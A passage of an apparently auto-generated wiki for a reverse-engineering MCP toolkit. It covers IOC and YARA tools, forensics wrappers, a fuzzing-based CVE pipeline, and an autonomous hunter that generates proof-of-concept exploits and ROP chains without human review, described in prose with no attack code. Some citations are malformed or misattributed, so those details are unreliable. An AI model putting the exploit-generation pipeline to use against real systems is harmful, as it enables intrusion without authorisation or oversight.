Sources:
- [reversecore_mcp/tools/analysis/__init__.py:129-132]()
- [reversecore_mcp/tools/analysis/__init__.py:154]()
- [reversecore_mcp/tools/analysis/patch_vuln_inference.py:36]()
- [reversecore_mcp/tools/analysis/patch_vuln_inference.py:48-56]()
- [reversecore_mcp/tools/analysis/patch_vuln_inference.py:61]()
- [reversecore_mcp/tools/analysis/patch_vuln_inference.py:62-81]()
- [reversecore_mcp/tools/analysis/patch_vuln_inference.py:83-101]()
- [reversecore_mcp/tools/analysis/patch_vuln_inference.py:103-110]()
- [reversecore_mcp/tools/analysis/patch_vuln_inference.py:132-150]()
- [tests/unit/tools/analysis/test_patch_vuln_inference.py:27-35]()
- [tests/unit/tools/analysis/test_patch_vuln_inference.py:48-50]()
- [tests/unit/tools/analysis/test_patch_vuln_inference.py:81-105]()
- [tests/unit/tools/analysis/test_patch_vuln_inference.py:107-110]()
- [tests/unit/tools/analysis/test_patch_vuln_inference.py:166-167]()
- [tests/unit/tools/analysis/test_patch_vuln_inference.py:170-173]()

## VirusTotal Lookup

The `vt_lookup` tool [reversecore_mcp/tools/analysis/__init__.py:160]() integrates with the VirusTotal API to retrieve threat intelligence for a given file hash.

### Implementation Details

The `vt_lookup` function (defined in `reversecore_mcp/tools/analysis/vt_lookup.py`, but not shown in provided content) would:
1. Take a file hash (MD5, SHA1, or SHA256) as input.
2. Validate the hash format.
3. Make an authenticated request to the VirusTotal API.
4. Parse the JSON response, extracting relevant information such as detection ratios, scanner results, and behavioral reports.
5. Return a `ToolResult` containing the VirusTotal report.

This tool is essential for quickly assessing the reputation and known maliciousness of a binary.

Sources:
- [reversecore_mcp/tools/analysis/__init__.py:160]()

---

# Page: Malware Analysis Tools — Threat Detection, IOCs, YARA, and Exploit Generation

# Malware Analysis Tools — Threat Detection, IOCs, YARA, and Exploit Generation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.pre-commit-config.yaml](.pre-commit-config.yaml)
- [AGENTS.md](AGENTS.md)
- [docs/user-guide/threat-detection.md](docs/user-guide/threat-detection.md)
- [reversecore_mcp/core/extension.py](reversecore_mcp/core/extension.py)
- [reversecore_mcp/core/memory.py](reversecore_mcp/core/memory.py)
- [reversecore_mcp/core/resilience.py](reversecore_mcp/core/resilience.py)
- [reversecore_mcp/core/validators.py](reversecore_mcp/core/validators.py)
- [reversecore_mcp/tools/analysis/crash_triage.py](reversecore_mcp/tools/analysis/crash_triage.py)
- [reversecore_mcp/tools/malware/adaptive_vaccine.py](reversecore_mcp/tools/malware/adaptive_vaccine.py)
- [reversecore_mcp/tools/malware/autonomous_hunter.py](reversecore_mcp/tools/malware/autonomous_hunter.py)
- [reversecore_mcp/tools/malware/dormant_detector.py](reversecore_mcp/tools/malware/dormant_detector.py)
- [reversecore_mcp/tools/malware/ioc_tools.py](reversecore_mcp/tools/malware/ioc_tools.py)
- [reversecore_mcp/tools/malware/poc_generator.py](reversecore_mcp/tools/malware/poc_generator.py)
- [reversecore_mcp/tools/malware/rop_builder.py](reversecore_mcp/tools/malware/rop_builder.py)
- [reversecore_mcp/tools/malware/vulnerability_hunter.py](reversecore_mcp/tools/malware/vulnerability_hunter.py)
- [reversecore_mcp/tools/malware/yara_tools.py](reversecore_mcp/tools/malware/yara_tools.py)
- [reversecore_mcp/tools/report/email.py](reversecore_mcp/tools/report/email.py)
- [tests/unit/analysis/test_crash_triage.py](tests/unit/analysis/test_crash_triage.py)
- [tests/unit/core/test_extension.py](tests/unit/core/test_extension.py)
- [tests/unit/core/test_extension_registry.py](tests/unit/core/test_extension_registry.py)
- [tests/unit/core/test_resilience_extended.py](tests/unit/core/test_resilience_extended.py)
- [tests/unit/core/test_resources.py](tests/unit/core/test_resources.py)
- [tests/unit/core/test_validators_extended.py](tests/unit/core/test_validators_extended.py)
- [tests/unit/tools/common/test_cli_tools_mocked.py](tests/unit/tools/common/test_cli_tools_mocked.py)
- [tests/unit/tools/common/test_tools_edge_cases.py](tests/unit/tools/common/test_tools_edge_cases.py)
- [tests/unit/tools/malware/test_adaptive_vaccine.py](tests/unit/tools/malware/test_adaptive_vaccine.py)
- [tests/unit/tools/malware/test_autonomous_hunter.py](tests/unit/tools/malware/test_autonomous_hunter.py)
- [tests/unit/tools/malware/test_dormant_detector.py](tests/unit/tools/malware/test_dormant_detector.py)
- [tests/unit/tools/malware/test_extract_iocs.py](tests/unit/tools/malware/test_extract_iocs.py)
- [tests/unit/tools/malware/test_ioc_tools.py](tests/unit/tools/malware/test_ioc_tools.py)
- [tests/unit/tools/malware/test_poc_generator.py](tests/unit/tools/malware/test_poc_generator.py)
- [tests/unit/tools/malware/test_rop_builder.py](tests/unit/tools/malware/test_rop_builder.py)
- [tests/unit/tools/malware/test_vulnerability_hunter.py](tests/unit/tools/malware/test_vulnerability_hunter.py)
- [tests/unit/tools/malware/test_yara_tools.py](tests/unit/tools/malware/test_yara_tools.py)
- [tests/unit/tools/test_backward_compat_shims.py](tests/unit/tools/test_backward_compat_shims.py)
- [tests/unit/tools/test_patch_explainer_alias.py](tests/unit/tools/test_patch_explainer_alias.py)
- [tests/unit/tools/test_report_tools_alias.py](tests/unit/tools/test_report_tools_alias.py)

</details>



## Purpose and Scope

The `MalwareToolsPlugin` subsystem (`reversecore_mcp/tools/malware/`) provides comprehensive automated capabilities for threat detection, Indicator of Compromise (IOC) extraction, YARA rule matching, static and hybrid vulnerability hunting, dormant logic bomb identification, and autonomous exploit generation (Proof-of-Concept synthesis and ROP chain building). This page covers the architectural design, implementation details, core data flows, and key functions of these malware analysis tools.

Sources: `reversecore_mcp/tools/malware/adaptive_vaccine.py:1-203]`, `reversecore_mcp/tools/malware/vulnerability_hunter.py:1-210]()`

---

## 1. Threat Detection and Behavioral Analysis (Adaptive Vaccine & Dormant Detector)

### Adaptive Vaccine
The Adaptive Vaccine tool (`reversecore_mcp/tools/malware/adaptive_vaccine.py`) generates defensive countermeasures from threat reports produced by tracing and analysis tools [reversecore_mcp/tools/malware/adaptive_vaccine.py:1-8]. It supports three actions via the `adaptive_vaccine` entry point: `yara` (rule generation), `patch` (binary patching via NOP injection or overrides), and `both` [reversecore_mcp/tools/malware/adaptive_vaccine.py:164-194].

Key validation and security functions include:
- `_validate_threat_report`: Sanitizes function names, addresses, and instruction payloads against injection attacks [reversecore_mcp/tools/malware/adaptive_vaccine.py:73-134].
- `_escape_yara_meta`: Escapes backslashes and double quotes for YARA metadata strings [reversecore_mcp/tools/malware/adaptive_vaccine.py:55-70].
- Pre-compiled regular expressions (`_YARA_FUNCTION_NAME_CLEAN`, `_YARA_ADDRESS_PATTERN`, `_YARA_CONTROL_CHARS`) optimize hot paths during rule formatting [reversecore_mcp/tools/malware/adaptive_vaccine.py:46-53].

Sources: `reversecore_mcp/tools/malware/adaptive_vaccine.py:1-203]()`

### Dormant Detector
The Dormant Detector (`reversecore_mcp/tools/malware/dormant_detector.py`) combines static heuristic inspection with partial emulation to discover hidden logic bombs or dormant triggers [reversecore_mcp/tools/malware/dormant_detector.py:1-6]. 

To mitigate false positives on legitimate software (such as game clients utilizing anti-cheat engines or rendering libraries), `_check_game_context` analyzes imported libraries (e.g., `d3d`, `opengl`, `steam_api`, `battleye`) and digital signatures in an isolated process pool worker (`_run_lief_game_context_worker`) [reversecore_mcp/tools/malware/dormant_detector.py:102-193]. JSON extraction from radare2 output is handled robustly via `_extract_json_safely` [reversecore_mcp/tools/malware/dormant_detector.py:46-61].

Sources: `reversecore_mcp/tools/malware/dormant_detector.py:1-193]()`

---

## 2. Vulnerability Hunting and Autonomous Pipeline

### Vulnerability Hunter
The Vulnerability Hunter (`reversecore_mcp/tools/malware/vulnerability_hunter.py`) performs static and taint-assisted vulnerability analysis [reversecore_mcp/tools/malware/vulnerability_hunter.py:1-13]. It embeds a categorized dangerous API database (`DANGEROUS_APIS`) tracking severity levels (critical, high, medium, low) and vulnerability categories such as buffer overflows, format string bugs, and command injections [reversecore_mcp/tools/malware/vulnerability_hunter.py:48-210].

```
+---------------------------------------------------------------------------------+
|                  Vulnerability Hunter Data Flow Architecture                    |
+---------------------------------------------------------------------------------+

       Binary Input
            │
            ▼
┌───────────────────────┐
| r2 Function Analysis  | ◄── r2_pool execution
└───────────────────────┘
            │
            ▼
┌───────────────────────┐
| DANGEROUS_APIS Lookup | ◄── Identifies strcpy, system, popen, etc.
└───────────────────────┘
            │
            ▼
┌───────────────────────┐
| Light Taint & Xrefs   | ◄── Traces user input reachability
└───────────────────────┘
            │
            ▼
┌───────────────────────┐
| Evidence & Triage     | ──► Produces Structured ToolResult with YARA Rules
└───────────────────────>
```
Sources: `reversecore_mcp/tools/malware/vulnerability_hunter.py:1-210]()`

### Autonomous Hunter Pipeline
The Autonomous Hunter (`reversecore_mcp/tools/malware/autonomous_hunter.py`) orchestrates an end-to-end exploit discovery workflow without human intervention [reversecore_mcp/tools/malware/autonomous_hunter.py:1-15]:
1. Enumerates functions using radare2 (`_enumerate_functions`), omitting import stubs and compiler helper stubs via `_should_analyze` [reversecore_mcp/tools/malware/autonomous_hunter.py:44-106].
2. Executes taint tracing and vulnerability analysis [reversecore_mcp/tools/malware/autonomous_hunter.py:6-8].
3. Triggers crash verification and local fuzzing campaigns [reversecore_mcp/tools/malware/autonomous_hunter.py:9].
4. Invokes proof-of-concept generation (`generate_poc_exploit`) and ROP chain assembly (`build_rop_chain`) for confirmed vulnerabilities [reversecore_mcp/tools/malware/autonomous_hunter.py:10-12].

Sources: `reversecore_mcp/tools/malware/autonomous_hunter.py:1-106]()`

---

## 3. Exploit Generation and ROP Building

### PoC Exploit Generator
The PoC Generator (`reversecore_mcp/tools/malware/poc_generator.py`) builds ready-to-run Python exploit scripts based on `pwntools` templates (`_POC_TEMPLATES`) for buffer overflows, format string vulnerabilities, and command injections [reversecore_mcp/tools/malware/poc_generator.py:1-162]. It inspects target binary architectures using the system `file` utility (`_detect_arch`) to configure endianness, pointer widths, and OS context [reversecore_mcp/tools/malware/poc_generator.py:170-206].

Sources: `reversecore_mcp/tools/malware/poc_generator.py:1-162]()`

### ROP Builder
The ROP Builder (`reversecore_mcp/tools/malware/rop_builder.py`) extracts return-oriented programming gadgets using `ROPgadget` (`_run_ropgadget`) and synthesizes robust control-flow hijacking chains (such as `ret2libc` or system shell execution) [tests/unit/tools/malware/test_rop_builder.py:33-111].

Sources: `tests/unit/tools/malware/test_rop_builder.py:1-111]()`

---

## 4. IOC Extraction and YARA Scanning

### IOC Extraction (`ioc_tools.py`)
The IOC extraction module (`reversecore_mcp/tools/malware/ioc_tools.py`) scans binary files or text inputs using pre-compiled regular expressions (`_IOC_IPV4_PATTERN`, `_IOC_URL_PATTERN`, `_IOC_MD5_PATTERN`, `_IOC_SHA256_PATTERN`, `_IOC_CVE_PATTERN`, `_IOC_REGISTRY_PATTERN`) [reversecore_mcp/tools/malware/ioc_tools.py:1-107]. 

Binary files are automatically detected via magic bytes inspection (`_BINARY_MAGIC`) and entropy/null-byte heuristics (`_is_binary_file`), followed by ASCII and wide UTF-16LE string extraction (`_extract_strings_from_binary`) to feed downstream regex matching [reversecore_mcp/tools/malware/ioc_tools.py:17-86]. Result volumes are bounded by `MAX_IOC_RESULTS_PER_CATEGORY` (10,000 entries) to prevent memory exhaustion [reversecore_mcp/tools/malware/ioc_tools.py:108-110].

Sources: `reversecore_mcp/tools/malware/ioc_tools.py:1-110]()`

### YARA Scanning (`yara_tools.py`)
The YARA tools module (`reversecore_mcp/tools/malware/yara_tools.py`) manages rule compilation, rule loading from the bundled repository (`rules/`), and high-performance in-memory scanning of target binaries or memory dumps.

Sources: `reversecore_mcp/tools/malware/ioc_tools.py:1-110]()`

---

## System Architecture and Code Entity Mapping

The following diagram bridges the natural language concepts of malware analysis and exploit generation to their concrete Python implementations and functions across the codebase.

```mermaid
graph TD
    UserReq[""NaturalLanguageRequest: Autonomous Hunt & Exploit""] --> AutoHunter[""autonomous_vuln_hunt() <br/> reversecore_mcp/tools/malware/autonomous_hunter.py""]

    AutoHunter --> EnumFunc[""_enumerate_functions() <br/> reversecore_mcp/tools/malware/autonomous_hunter.py""]
    AutoHunter --> VulnHunter[""vulnerability_hunter() <br/> reversecore_mcp/tools/malware/vulnerability_hunter.py""]
    
    VulnHunter --> APICheck[""DANGEROUS_APIS Lookup <br/> reversecore_mcp/tools/malware/vulnerability_hunter.py""]
    VulnHunter --> CrashTriage[""triage_crash() <br/> reversecore_mcp/tools/analysis/crash_triage.py""]

    CrashTriage --> PocGen[""generate_poc_exploit() <br/> reversecore_mcp/tools/malware/poc_generator.py""]
    CrashTriage --> RopBuilder[""build_rop_chain() <br/> reversecore_mcp/tools/malware/rop_builder.py""]

    PocGen --> PwnTemplates[""_POC_TEMPLATES <br/> reversecore_mcp/tools/malware/poc_generator.py""]
    RopBuilder --> GadgetRunner[""_run_ropgadget() <br/> reversecore_mcp/tools/malware/rop_builder.py""]
```
Sources: `reversecore_mcp/tools/malware/autonomous_hunter.py:1-106]()`, `reversecore_mcp/tools/malware/vulnerability_hunter.py:1-210]()`, `reversecore_mcp/tools/malware/poc_generator.py:36-162]()`, `reversecore_mcp/tools/malware/rop_builder.py:1-111]()`

---

## Threat Detection and IOC Extraction Pipeline

This diagram outlines how binary samples flow through IOC extraction and adaptive defense generation.

```mermaid
graph TD
    Binary[""BinaryFile / Sample""] --> IOCExtract[""extract_iocs() <br/> reversecore_mcp/tools/malware/ioc_tools.py""]
    Binary --> DormantDetect[""dormant_detector() <br/> reversecore_mcp/tools/malware/dormant_detector.py""]

    IOCExtract --> RegexMatch[""_IOC_IPV4_PATTERN & _IOC_SHA256_PATTERN <br/> reversecore_mcp/tools/malware/ioc_tools.py""]
    DormantDetect --> GameCtx[""_check_game_context() <br/> reversecore_mcp/tools/malware/dormant_detector.py""]

    DormantDetect --> ThreatRep[""Threat Report Object""]
    ThreatRep --> Vaccine[""adaptive_vaccine() <br/> reversecore_mcp/tools/malware/adaptive_vaccine.py""]

    Vaccine --> YaraRule[""_generate_yara_rule() <br/> reversecore_mcp/tools/malware/adaptive_vaccine.py""]
    Vaccine --> PatchBin[""_create_binary_patch() <br/> reversecore_mcp/tools/malware/adaptive_vaccine.py""]
```
Sources: `reversecore_mcp/tools/malware/ioc_tools.py:88-110]()`, `reversecore_mcp/tools/malware/dormant_detector.py:129-193]()`, `reversecore_mcp/tools/malware/adaptive_vaccine.py:164-203]()`

---

# Page: CVE Hunter — Automated Vulnerability Discovery Pipeline

# CVE Hunter — Automated Vulnerability Discovery Pipeline

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [reversecore_mcp/benchmarks/runner.py](reversecore_mcp/benchmarks/runner.py)
- [reversecore_mcp/tools/cve_hunter/__init__.py](reversecore_mcp/tools/cve_hunter/__init__.py)
- [reversecore_mcp/tools/cve_hunter/asan_crash_triager.py](reversecore_mcp/tools/cve_hunter/asan_crash_triager.py)
- [reversecore_mcp/tools/cve_hunter/cve_hunt_pipeline.py](reversecore_mcp/tools/cve_hunter/cve_hunt_pipeline.py)
- [reversecore_mcp/tools/cve_hunter/cve_hunter_tools.py](reversecore_mcp/tools/cve_hunter/cve_hunter_tools.py)
- [reversecore_mcp/tools/cve_hunter/harness_synthesizer.py](reversecore_mcp/tools/cve_hunter/harness_synthesizer.py)
- [reversecore_mcp/tools/cve_hunter/hybrid_fuzz_orchestrator.py](reversecore_mcp/tools/cve_hunter/hybrid_fuzz_orchestrator.py)
- [reversecore_mcp/tools/cve_hunter/poc_minimizer.py](reversecore_mcp/tools/cve_hunter/poc_minimizer.py)
- [tests/unit/tools/cve_hunter/test_asan_crash_triager.py](tests/unit/tools/cve_hunter/test_asan_crash_triager.py)
- [tests/unit/tools/cve_hunter/test_cve_hunt_pipeline.py](tests/unit/tools/cve_hunter/test_cve_hunt_pipeline.py)
- [tests/unit/tools/cve_hunter/test_harness_synthesizer.py](tests/unit/tools/cve_hunter/test_harness_synthesizer.py)
- [tests/unit/tools/cve_hunter/test_hybrid_fuzz_orchestrator.py](tests/unit/tools/cve_hunter/test_hybrid_fuzz_orchestrator.py)
- [tests/unit/tools/cve_hunter/test_poc_minimizer.py](tests/unit/tools/cve_hunter/test_poc_minimizer.py)

</details>



## Purpose and Scope
The **CVE Hunter** subsystem (`reversecore_mcp/tools/cve_hunter/`) is an enterprise-grade automated vulnerability discovery, triaging, and proof-of-concept (PoC) generation pipeline tailored for C/C++ binaries and source headers. It integrates harness synthesis, hybrid fuzzing (AFL++/LibFuzzer coupled with `angr` concolic execution), AddressSanitizer (ASan) crash log parsing, automated CVSS v3.1 scoring, delta-debugging testcase minimization, and security advisory drafting into a unified pipeline accessible via FastMCP tool endpoints [reversecore_mcp/tools/cve_hunter/cve_hunter_tools.py:1-171]().

---

## 1. Architecture and Subsystem Pipeline

The CVE Hunter workflow guides an analyst or autonomous agent from raw headers/binaries to vendor-ready security advisories. 

### Diagram: CVE Hunter Pipeline & Code Entity Mapping
```mermaid
graph TD
    subgraph NaturalLanguageSpace ["Natural Language / User Goal"]
        A["Header Parsing & Harness Generation"] --> B["Hybrid Fuzzing & Concolic Solving"]
        B --> C["ASan Crash Triage & CVSS Scoring"]
        C --> D["Testcase Minimization & PoC Generation"]
        D --> E["Unified Pipeline & Advisory Report"]
    end

    subgraph CodeEntitySpace ["Code Entity Space"]
        F["synthesize_fuzz_harness_impl() \n [reversecore_mcp/tools/cve_hunter/harness_synthesizer.py]()"] --> G["run_hybrid_fuzz_impl() \n [reversecore_mcp/tools/cve_hunter/hybrid_fuzz_orchestrator.py]()"]
        G --> H["triage_crash_impl() \n [reversecore_mcp/tools/cve_hunter/asan_crash_triager.py]()"]
        H --> I["minimize_poc_impl() \n [reversecore_mcp/tools/cve_hunter/poc_minimizer.py]()"]
        I --> J["hunt_cve_pipeline_impl() \n [reversecore_mcp/tools/cve_hunter/cve_hunt_pipeline.py]()"]
    end

    A -.-> F
    B -.-> G
    C -.-> H
    D -.-> I
    E -.-> J
```
**Sources:** `reversecore_mcp/tools/cve_hunter/harness_synthesizer.py:1-201]`, `[reversecore_mcp/tools/cve_hunter/hybrid_fuzz_orchestrator.py:1-110]`, `[reversecore_mcp/tools/cve_hunter/asan_crash_triager.py:1-170]`, `[reversecore_mcp/tools/cve_hunter/poc_minimizer.py:1-135]`, `[reversecore_mcp/tools/cve_hunter/cve_hunt_pipeline.py:1-176]()`

---

## 2. Harness Synthesis and Dictionary Generation (`harness_synthesizer.py`)

When targeting libraries or parsers defined via header files (`.h`), the pipeline automatically parses function signatures and extracts format tokens to build a compile-ready `LLVMFuzzerTestOneInput` harness and AFL/LibFuzzer dictionary (`.dict`).

### Key Functions
* `parse_header_for_parser_functions(header_content: str)`: Scans C/C++ header source using regex patterns (`_FUNC_SIGNATURE_PATTERN`) to identify candidate parser entrypoints matching buffer and size parameters [reversecore_mcp/tools/cve_hunter/harness_synthesizer.py:57-201]().
* `extract_format_tokens_from_sample(sample_bytes: bytes, max_tokens: int)`: Matches known magic byte signatures (PNG, ZIP, PDF, ELF, etc.) and extracts printable chunk headers or ASCII strings to seed the fuzzer dictionary [reversecore_mcp/tools/cve_hunter/harness_synthesizer.py:89-123]().
* `build_afl_dictionary(tokens: list[str])`: Formats extracted tokens into `.dict` entries [reversecore_mcp/tools/cve_hunter/harness_synthesizer.py:125-142]().
* `synthesize_fuzz_harness_impl(...)`: Orchestrates header inspection, sample loading, and C++ harness generation [reversecore_mcp/tools/cve_hunter/harness_synthesizer.py:1-201]().

**Sources:** `reversecore_mcp/tools/cve_hunter/harness_synthesizer.py:1-411()`

---

## 3. Hybrid Fuzzing Orchestrator (`hybrid_fuzz_orchestrator.py`)

The hybrid fuzzer executes compiled LibFuzzer/AFL++ targets wrapped with AddressSanitizer (`-fsanitize=address,fuzzer`). When coverage stalls or branch constraints block deeper execution paths, it delegates symbolic execution to `angr`.

### Key Functions & Execution Flow
* `run_hybrid_fuzz_impl(...)`: Sets up an isolated workspace scratch directory (`.cache/fuzz/run_*`), copies seed corpora, executes the binary process asynchronously via `execute_subprocess_async`, and monitors output for crash artifacts [reversecore_mcp/tools/cve_hunter/hybrid_fuzz_orchestrator.py:90-170]().
* `solve_branch_constraints_angr(binary_path, target_address, find_magic_bytes)`: Initializes an `angr.Project`, creates symbolic bit vectors (`claripy.BVS`), explores target states, and extracts concrete byte solutions to inject as new fuzzer seed inputs [reversecore_mcp/tools/cve_hunter/hybrid_fuzz_orchestrator.py:47-87]().

### Diagram: Hybrid Fuzzing & Concolic Solver Dataflow
```mermaid
graph TD
    Start["run_hybrid_fuzz_impl() \n [reversecore_mcp/tools/cve_hunter/hybrid_fuzz_orchestrator.py]()"] --> Prep["Prepare Isolated Workspace & Seeds"]
    Prep --> Fuzz["Execute LibFuzzer / AFL++ Target"]
    Fuzz --> Check{"Coverage Stalled / Crash Found?"}
    Check -- "Crash Found" --> Triage["Capture Crash Artifact & Log"]
    Check -- "Stalled / Magic Bytes" --> Angr["solve_branch_constraints_angr() \n [reversecore_mcp/tools/cve_hunter/hybrid_fuzz_orchestrator.py]()"]
    Angr --> Inject["Inject Solved Seeds into Fuzzer Queue"]
    Inject --> Fuzz
```
**Sources:** `reversecore_mcp/tools/cve_hunter/hybrid_fuzz_orchestrator.py:1-343()`

---

## 4. ASan Crash Triager and CVSS Scoring (`asan_crash_triager.py`)

When a fuzzer or testcase triggers a memory error, raw sanitizer logs are parsed into structured diagnostics mapping directly to Common Weakness Enumeration (CWE) categories and automated CVSS v3.1 ratings.

### Key Components & Data Structures
* `CWE_MAP`: Dictionary mapping sanitizer bug types (`heap-buffer-overflow`, `heap-use-after-free`, `double-free`, etc.) to CWE identifiers (`CWE-122`, `CWE-416`, `CWE-415`) and base severities [reversecore_mcp/tools/cve_hunter/asan_crash_triager.py:32-83]().
* `parse_asan_stack_trace(lines)`: Extracts stack frames while filtering out internal sanitizer runtime wrappers [reversecore_mcp/tools/cve_hunter/asan_crash_triager.py:86-121]().
* `calculate_cvss_score(bug_type, access_type, access_size)`: Computes CVSS v3.1 vector strings, numerical scores, and severity ratings based on access attributes (e.g. heap write overflow yielding `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H` with score `8.8`) [reversecore_mcp/tools/cve_hunter/asan_crash_triager.py:124-168]().
* `triage_asan_log(asan_output)`: Parses complete logs into structured dictionary objects [reversecore_mcp/tools/cve_hunter/asan_crash_triager.py:171-199]().

**Sources:** `reversecore_mcp/tools/cve_hunter/asan_crash_triager.py:1-356()`

---

## 5. PoC Minimizer and Standalone Script Generation (`poc_minimizer.py`)

To eliminate noise from large fuzz crash testcases, the `poc_minimizer` subsystem performs delta-debugging and emits standalone reproduction scripts.

### Key Functions
* `minimize_poc_impl(...)`: Bisects crash inputs to isolate the minimal crashing byte sequence [reversecore_mcp/tools/cve_hunter/poc_minimizer.py]() (see unit tests at `tests/unit/tools/cve_hunter/test_poc_minimizer.py:1-161]`).
* `generate_python_poc_script(...)`: Emits a standalone Python reproduction script using `subprocess` and temporary files [reversecore_mcp/tools/cve_hunter/poc_minimizer.py:123-193]().
* `generate_c_poc_harness(...)`: Embeds the minimized payload bytes into a C byte array (`g_poc_payload[]`) with size safety checks (`MAX_C_POC_PAYLOAD_SIZE = 65536`) to generate a standalone C reproduction harness [reversecore_mcp/tools/cve_hunter/poc_minimizer.py:1-199]().

**Sources:** `reversecore_mcp/tools/cve_hunter/poc_minimizer.py:1-583()`, `tests/unit/tools/cve_hunter/test_poc_minimizer.py:1-161()`

---

## 6. Unified Hunt Pipeline (`cve_hunt_pipeline.py`) & Tool Endpoints (`cve_hunter_tools.py`)

The unified pipeline connects harness validation, fuzzing, triaging, minimization, and advisory generation into a single execution flow.

### Key Functions
* `hunt_cve_pipeline_impl(...)`: Validates target paths (rejecting raw source/header files with `UNSUPPORTED_TARGET_TYPE` and enforcing compiled LibFuzzer executables), runs fuzzing, triages crashes, minimizes testcases, and compiles findings [reversecore_mcp/tools/cve_hunter/cve_hunt_pipeline.py:129-176]().
* `generate_cve_advisory_markdown(...)`: Compiles structured JSON triage data, faulting callstacks, evidence provenance, and PoC scripts into a formal Markdown Security Advisory draft [reversecore_mcp/tools/cve_hunter/cve_hunt_pipeline.py:33-126]().
* FastMCP Tool Endpoints (`cve_hunter_tools.py`): Exposes `cve_synthesize_harness`, `cve_fuzz_target`, `cve_triage_crash`, `cve_minimize_poc`, and `hunt_cve_vulnerabilities` decorated with `@handle_tool_errors` [reversecore_mcp/tools/cve_hunter/cve_hunter_tools.py:1-171]().

**Sources:** `reversecore_mcp/tools/cve_hunter/cve_hunt_pipeline.py:1-507()`, `reversecore_mcp/tools/cve_hunter/cve_hunter_tools.py:1-172()`

---

## 7. Benchmark Runner Integration (`benchmarks/runner.py`)

The CVE Hunter pipeline integrates directly with the automated evaluation suite via `BenchmarkRunner`, allowing continuous validation of tool accuracy, true-positive rates (TPR), and time-to-crash (TTC) metrics against curated C/C++ vulnerability corpora [reversecore_mcp/benchmarks/runner.py:1-569]().

### Key Integration Points
* `BenchmarkRunner.run_target(...)`: Executes the discovery pipeline against a ground-truth definition (`TargetGroundTruth`), measuring performance metrics and scoring concordance [reversecore_mcp/benchmarks/runner.py:61-140]().
* `BenchmarkRunner.run_suite(...)`: Orchestrates concurrent benchmark execution across filtered corpus subsets with configurable worker pools and timeout enforcement [reversecore_mcp/benchmarks/runner.py:141-184]().

**Sources:** `reversecore_mcp/benchmarks/runner.py:1-184()`

---

# Page: Forensics Tools — Memory, Network, Disk, and Artifact Analysis

# Forensics Tools — Memory, Network, Disk, and Artifact Analysis

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [reversecore_mcp/tools/forensics/artifact.py](reversecore_mcp/tools/forensics/artifact.py)
- [reversecore_mcp/tools/forensics/disk.py](reversecore_mcp/tools/forensics/disk.py)
- [reversecore_mcp/tools/forensics/memory.py](reversecore_mcp/tools/forensics/memory.py)
- [reversecore_mcp/tools/forensics/network.py](reversecore_mcp/tools/forensics/network.py)
- [tests/conftest.py](tests/conftest.py)
- [tests/integration/test_cli_tools.py](tests/integration/test_cli_tools.py)
- [tests/integration/test_volatility_cli.py](tests/integration/test_volatility_cli.py)
- [tests/unit/tools/forensics/test_artifact_tools.py](tests/unit/tools/forensics/test_artifact_tools.py)
- [tests/unit/tools/forensics/test_disk_tools.py](tests/unit/tools/forensics/test_disk_tools.py)
- [tests/unit/tools/forensics/test_memory_tools.py](tests/unit/tools/forensics/test_memory_tools.py)
- [tests/unit/tools/forensics/test_network_tools.py](tests/unit/tools/forensics/test_network_tools.py)

</details>



## Purpose and Scope
This page covers the implementation details of the forensic analysis subsystem within the `Reversecore_MCP` codebase, encapsulated primarily by `ForensicsToolsPlugin` and its underlying modules. The forensic tools provide deep inspection capabilities across four major domains:
1. **Memory Analysis**: Powered by Volatility3 [reversecore_mcp/tools/forensics/memory.py:1-5] for process enumeration, injection detection, module dumping, and string extraction.
2. **Network Forensics**: Pure Python packet analysis using Scapy [reversecore_mcp/tools/forensics/network.py:1-5] for connection profiling, DNS extraction, and TCP stream reassembly.
3. **Disk Forensics**: Backed by Sleuth Kit CLI (`mmls`, `fls`, `icat`) [reversecore_mcp/tools/forensics/disk.py:1-6] for partition mapping, filesystem listing, and deleted file recovery.
4. **Artifact Analysis**: Cross-domain artifact collection, IoC correlation, YARA rule generation, and timeline construction [reversecore_mcp/tools/forensics/artifact.py:1-6].

---

## 3.5.1 Volatility3 Memory Forensics Architecture

The memory forensics module provides robust execution wrappers around the Volatility3 framework. Because raw memory dumps can be massive, operations support caching and asynchronous task queuing [reversecore_mcp/tools/forensics/memory.py:3-5].

### Key Functions and OS Namespace Enforcement
Volatility3 plugins require strict OS-qualified namespaces (e.g., `windows.pslist`, `linux.pslist`, `mac.pslist`) [reversecore_mcp/tools/forensics/memory.py:120-136]. Unqualified names trigger an immediate rejection with a descriptive hint via `_plugin_namespace_error` [reversecore_mcp/tools/forensics/memory.py:140-153]:
- `memory_analyze(dump_path, plugin, extra_args)`: Executes arbitrary Volatility plugins and parses JSON stdout.
- `memory_list_processes(dump_path, include_hidden)`: Enumerates processes using `windows.pslist` and cross-references with `windows.psscan` to locate hidden/unlinked processes.
- `memory_detect_injections(dump_path, pid)`: Scans memory regions for RWX permissions or anomalous shellcode signatures using `windows.malfind`.
- `memory_extract_strings(dump_path, min_length)`: Streams bounded ASCII and Unicode strings without loading the entire dump into memory.
- `memory_dump_module(dump_path, process_name, module_name, output_dir)`: Extracts specific DLLs or executables from process address spaces.
- `memory_list_symbols(dump_path)`: Queries symbol table compatibility and kernel metadata.

### String Extraction and Bounded Summaries
The helper class `_StringSummary` and the generator `_iter_ascii_strings` ensure memory bounds safety when processing large core dumps [reversecore_mcp/tools/forensics/memory.py:32-117]. Strings are scanned in chunked increments (`chunk_size=65_536`) to prevent memory exhaustion [reversecore_mcp/tools/forensics/memory.py:78-89].

```mermaid
graph TD
    A["memory_extract_strings"] --> B["_iter_ascii_strings"]
    B --> C["_StringSummary"]
    C --> D["IPPatternMatcher"]
    C --> E["URLPatternMatcher"]
    C --> F["BoundedResultBuffer"]

    subgraph "Code Entity Space"
        A
        B
        C
        D
        E
        F
    end
```
*Sources: [reversecore_mcp/tools/forensics/memory.py:32-117]*

Sources: [reversecore_mcp/tools/forensics/memory.py:1-178]

---

## 3.5.2 Scapy PCAP Network Forensics

Network forensics are implemented in pure Python using Scapy, requiring no external system CLIs and ensuring high portability in containerized environments [reversecore_mcp/tools/forensics/network.py:1-5].

### Protocol Analysis and Connection Profiling
